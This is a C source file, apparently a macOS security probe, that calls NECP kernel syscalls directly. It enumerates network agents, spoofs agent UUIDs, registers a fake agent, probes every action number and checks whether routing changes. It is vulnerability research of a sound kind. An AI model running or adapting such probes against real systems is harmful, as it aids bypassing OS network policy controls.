// necp_agent_spoof_v2.c — NECP agent UUID spoofing via syscalls
// Build: clang -o necp_agent_spoof_v2 necp_agent_spoof_v2.c

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <uuid/uuid.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <sys/time.h>
#include <fcntl.h>
#include <sys/syscall.h>

#ifndef MIN
#define MIN(a,b) ((a) < (b) ? (a) : (b))
#endif

// NECP syscall numbers (macOS arm64)
#define SYS_necp_open 501
#define SYS_necp_client_action 502

// NECP actions
#define NECP_CLIENT_ACTION_ADD          1
#define NECP_CLIENT_ACTION_REMOVE       2
#define NECP_CLIENT_ACTION_COPY_PARAMETERS 3
#define NECP_CLIENT_ACTION_COPY_RESULT  4
#define NECP_CLIENT_ACTION_COPY_LIST    5
#define NECP_CLIENT_ACTION_REQUEST_NEXUS 6
#define NECP_CLIENT_ACTION_AGENT        7
#define NECP_CLIENT_ACTION_COPY_AGENT   8
#define NECP_CLIENT_ACTION_COPY_INTERFACE 9
#define NECP_CLIENT_ACTION_SET_STATISTICS 10
#define NECP_CLIENT_ACTION_COPY_ROUTE_STATISTICS 11
#define NECP_CLIENT_ACTION_AGENT_USE    12
#define NECP_CLIENT_ACTION_MAP_SYSCTLS  13
#define NECP_CLIENT_ACTION_UPDATE_CACHE 14
#define NECP_CLIENT_ACTION_COPY_CLIENT_UPDATE 15
#define NECP_CLIENT_ACTION_COPY_UPDATED_RESULT 16
#define NECP_CLIENT_ACTION_ADD_FLOW     17
#define NECP_CLIENT_ACTION_REMOVE_FLOW  18

// NECP TLV types
#define NECP_TLV_ATTRIBUTE_DOMAIN       1
#define NECP_TLV_ATTRIBUTE_ACCOUNT      2
#define NECP_TLV_ATTRIBUTE_APPLICATION  3
#define NECP_TLV_IF_INDEX               4
#define NECP_TLV_AGENT                  17
#define NECP_TLV_AGENT_SESSION          18

static int necp_fd_open(void) {
    return syscall(SYS_necp_open, 0);
}

static int necp_action(int fd, uint32_t action, uuid_t client_id,
                       size_t client_id_len, void *buffer, size_t buffer_size) {
    return syscall(SYS_necp_client_action, fd, action, client_id,
                   client_id_len, buffer, buffer_size);
}

// Helper: build TLV
static size_t tlv_add(uint8_t *buf, size_t offset, uint8_t type, const void *data, uint32_t len) {
    buf[offset++] = type;
    memcpy(buf + offset, &len, 4);
    offset += 4;
    if (data && len > 0) {
        memcpy(buf + offset, data, len);
        offset += len;
    }
    return offset;
}

static void enumerate_agents(void) {
    printf("=== NECP Agent Enumeration ===\n");

    int fd = necp_fd_open();
    if (fd < 0) {
        printf("  necp_open failed: errno=%d (%s)\n\n", errno, strerror(errno));
        return;
    }
    printf("  necp_open: fd=%d\n", fd);

    // List all clients
    uint8_t list_buf[65536] = {0};
    int ret = necp_action(fd, NECP_CLIENT_ACTION_COPY_LIST, NULL, 0,
                          list_buf, sizeof(list_buf));
    if (ret < 0) {
        printf("  COPY_LIST failed: errno=%d (%s)\n", errno, strerror(errno));
        close(fd);
        return;
    }

    // ret is the number of bytes returned
    int uuid_count = ret / 16;
    printf("  NECP clients: %d (ret=%d bytes)\n", uuid_count, ret);

    // Try COPY_AGENT for each
    int agent_count = 0;
    for (int i = 0; i < uuid_count && i < 30; i++) {
        uuid_t uid;
        memcpy(uid, list_buf + i * 16, 16);

        uint8_t agent_buf[4096] = {0};
        ret = necp_action(fd, NECP_CLIENT_ACTION_COPY_AGENT, uid, sizeof(uuid_t),
                          agent_buf, sizeof(agent_buf));
        if (ret > 0) {
            agent_count++;
            char uuid_str[37];
            uuid_unparse(uid, uuid_str);
            printf("  Agent[%d]: %s (%d bytes)\n", agent_count, uuid_str, ret);

            // Parse agent data — look for readable info
            printf("    data: ");
            for (int j = 0; j < MIN(ret, 64); j++) {
                printf("%02x", agent_buf[j]);
            }
            printf("\n");

            // Check for ASCII strings in agent data
            printf("    ascii: ");
            for (int j = 0; j < MIN(ret, 128); j++) {
                printf("%c", (agent_buf[j] >= 0x20 && agent_buf[j] < 0x7f) ? agent_buf[j] : '.');
            }
            printf("\n");
        }
    }
    printf("  Agents with data: %d / %d\n\n", agent_count, uuid_count);
    close(fd);
}

static void test_agent_spoofing(void) {
    printf("=== Agent UUID Spoofing Tests ===\n");

    int fd = necp_fd_open();
    if (fd < 0) {
        printf("  necp_open failed\n\n");
        return;
    }

    // Create a client
    uuid_t client_id;
    uuid_generate(client_id);

    uint8_t tlv[512];
    size_t off = 0;

    // Add domain attribute
    const char *domain = "test.necp.agent.spoof";
    off = tlv_add(tlv, off, NECP_TLV_ATTRIBUTE_DOMAIN, domain, strlen(domain));

    int ret = necp_action(fd, NECP_CLIENT_ACTION_ADD, client_id, sizeof(uuid_t),
                          tlv, off);
    printf("  ADD client: ret=%d, errno=%d\n", ret, ret < 0 ? errno : 0);

    // Test 1: COPY_AGENT with random UUID
    printf("\n  --- Test 1: COPY_AGENT with random UUID ---\n");
    uuid_t random_uuid;
    uuid_generate(random_uuid);
    uint8_t agent_buf[4096] = {0};
    ret = necp_action(fd, NECP_CLIENT_ACTION_COPY_AGENT, random_uuid, sizeof(uuid_t),
                      agent_buf, sizeof(agent_buf));
    printf("  COPY_AGENT(random): ret=%d, errno=%d\n", ret, ret < 0 ? errno : 0);

    // Test 2: AGENT_USE with random UUID
    printf("\n  --- Test 2: AGENT_USE with spoofed UUID ---\n");
    uint8_t use_tlv[64];
    size_t use_off = 0;
    use_off = tlv_add(use_tlv, use_off, NECP_TLV_AGENT, random_uuid, 16);

    ret = necp_action(fd, NECP_CLIENT_ACTION_AGENT_USE, client_id, sizeof(uuid_t),
                      use_tlv, use_off);
    printf("  AGENT_USE(spoofed): ret=%d, errno=%d (%s)\n",
           ret, ret < 0 ? errno : 0, ret < 0 ? strerror(errno) : "ok");

    // Test 3: Register as agent
    printf("\n  --- Test 3: Register as fake agent ---\n");
    uuid_t fake_agent;
    uuid_generate(fake_agent);
    uint8_t reg_tlv[64];
    size_t reg_off = 0;
    reg_off = tlv_add(reg_tlv, reg_off, NECP_TLV_AGENT_SESSION, fake_agent, 16);

    ret = necp_action(fd, NECP_CLIENT_ACTION_AGENT, fake_agent, sizeof(uuid_t),
                      reg_tlv, reg_off);
    printf("  AGENT register: ret=%d, errno=%d (%s)\n",
           ret, ret < 0 ? errno : 0, ret < 0 ? strerror(errno) : "ok");

    // Test 4: Copy result to see if agent affects routing
    printf("\n  --- Test 4: Copy result after agent manipulation ---\n");
    uint8_t result_buf[4096] = {0};
    ret = necp_action(fd, NECP_CLIENT_ACTION_COPY_RESULT, client_id, sizeof(uuid_t),
                      result_buf, sizeof(result_buf));
    printf("  COPY_RESULT: ret=%d, errno=%d\n", ret, ret < 0 ? errno : 0);
    if (ret > 0) {
        printf("  Result (%d bytes): ", ret);
        for (int i = 0; i < MIN(ret, 80); i++) {
            printf("%02x", result_buf[i]);
        }
        printf("\n");
        // Look for interface index, route info
        printf("  ascii: ");
        for (int i = 0; i < MIN(ret, 128); i++) {
            printf("%c", (result_buf[i] >= 0x20 && result_buf[i] < 0x7f) ? result_buf[i] : '.');
        }
        printf("\n");
    }

    // Test 5: Copy interface
    printf("\n  --- Test 5: Copy interface info ---\n");
    for (uint32_t ifidx = 1; ifidx <= 5; ifidx++) {
        uint8_t if_buf[4096] = {0};
        memcpy(if_buf, &ifidx, 4);
        ret = necp_action(fd, NECP_CLIENT_ACTION_COPY_INTERFACE, NULL, 0,
                          if_buf, sizeof(if_buf));
        if (ret > 0) {
            printf("  Interface %u: %d bytes\n", ifidx, ret);
            printf("    data: ");
            for (int i = 0; i < MIN(ret, 48); i++) printf("%02x", if_buf[i]);
            printf("\n    ascii: ");
            for (int i = 0; i < MIN(ret, 64); i++)
                printf("%c", (if_buf[i] >= 0x20 && if_buf[i] < 0x7f) ? if_buf[i] : '.');
            printf("\n");
        } else if (ret < 0 && errno != ENOENT) {
            printf("  Interface %u: errno=%d (%s)\n", ifidx, errno, strerror(errno));
        }
    }

    // Test 6: Map sysctls
    printf("\n  --- Test 6: Map sysctls ---\n");
    ret = necp_action(fd, NECP_CLIENT_ACTION_MAP_SYSCTLS, NULL, 0, NULL, 0);
    printf("  MAP_SYSCTLS: ret=%d, errno=%d (%s)\n",
           ret, ret < 0 ? errno : 0, ret < 0 ? strerror(errno) : "ok");

    // Test 7: Enumerate all actions 1-27
    printf("\n  --- Test 7: Probe all NECP actions ---\n");
    for (int action = 1; action <= 27; action++) {
        uint8_t probe_buf[256] = {0};
        ret = necp_action(fd, action, client_id, sizeof(uuid_t),
                          probe_buf, sizeof(probe_buf));
        if (ret >= 0) {
            printf("  Action %2d: ret=%d\n", action, ret);
        } else {
            printf("  Action %2d: errno=%d (%s)\n", action, errno, strerror(errno));
        }
    }

    // Clean up
    necp_action(fd, NECP_CLIENT_ACTION_REMOVE, client_id, sizeof(uuid_t), NULL, 0);
    close(fd);
    printf("\n");
}

static void test_routing_impact(void) {
    printf("=== Routing Impact Test ===\n");

    // Get baseline route
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in dst = {0};
    dst.sin_family = AF_INET;
    dst.sin_port = htons(443);
    inet_pton(AF_INET, "8.8.8.8", &dst.sin_addr);

    // Non-blocking connect
    int flags = fcntl(sock, F_GETFL, 0);
    fcntl(sock, F_SETFL, flags | 0x0004); // O_NONBLOCK

    connect(sock, (struct sockaddr *)&dst, sizeof(dst));
    struct sockaddr_in local = {0};
    socklen_t local_len = sizeof(local);
    getsockname(sock, (struct sockaddr *)&local, &local_len);

    char local_ip[INET_ADDRSTRLEN];
    inet_ntop(AF_INET, &local.sin_addr, local_ip, sizeof(local_ip));
    printf("  Baseline route to 8.8.8.8: via %s\n", local_ip);
    close(sock);

    // Create NECP client with spoofed agent and check if routing changes
    int fd = necp_fd_open();
    if (fd < 0) { printf("  Cannot test NECP\n\n"); return; }

    uuid_t client_id;
    uuid_generate(client_id);

    uint8_t tlv[256];
    size_t off = 0;
    const char *domain = "8.8.8.8";
    off = tlv_add(tlv, off, NECP_TLV_ATTRIBUTE_DOMAIN, domain, strlen(domain));

    // Add a spoofed agent UUID
    uuid_t fake_agent;
    uuid_generate(fake_agent);
    off = tlv_add(tlv, off, NECP_TLV_AGENT, fake_agent, 16);

    necp_action(fd, NECP_CLIENT_ACTION_ADD, client_id, sizeof(uuid_t), tlv, off);

    // Check route again
    sock = socket(AF_INET, SOCK_STREAM, 0);
    flags = fcntl(sock, F_GETFL, 0);
    fcntl(sock, F_SETFL, flags | 0x0004);
    connect(sock, (struct sockaddr *)&dst, sizeof(dst));
    memset(&local, 0, sizeof(local));
    local_len = sizeof(local);
    getsockname(sock, (struct sockaddr *)&local, &local_len);
    inet_ntop(AF_INET, &local.sin_addr, local_ip, sizeof(local_ip));
    printf("  After fake agent: via %s\n", local_ip);
    close(sock);

    necp_action(fd, NECP_CLIENT_ACTION_REMOVE, client_id, sizeof(uuid_t), NULL, 0);
    close(fd);

    printf("\n");
}

int main(void) {
    printf("NECP Agent UUID Spoofing Impact Analysis v2\n");
    printf("=============================================\n");
    printf("PID: %d, UID: %d\n\n", getpid(), getuid());

    enumerate_agents();
    test_agent_spoofing();
    test_routing_impact();

    printf("=== Done ===\n");
    return 0;
}
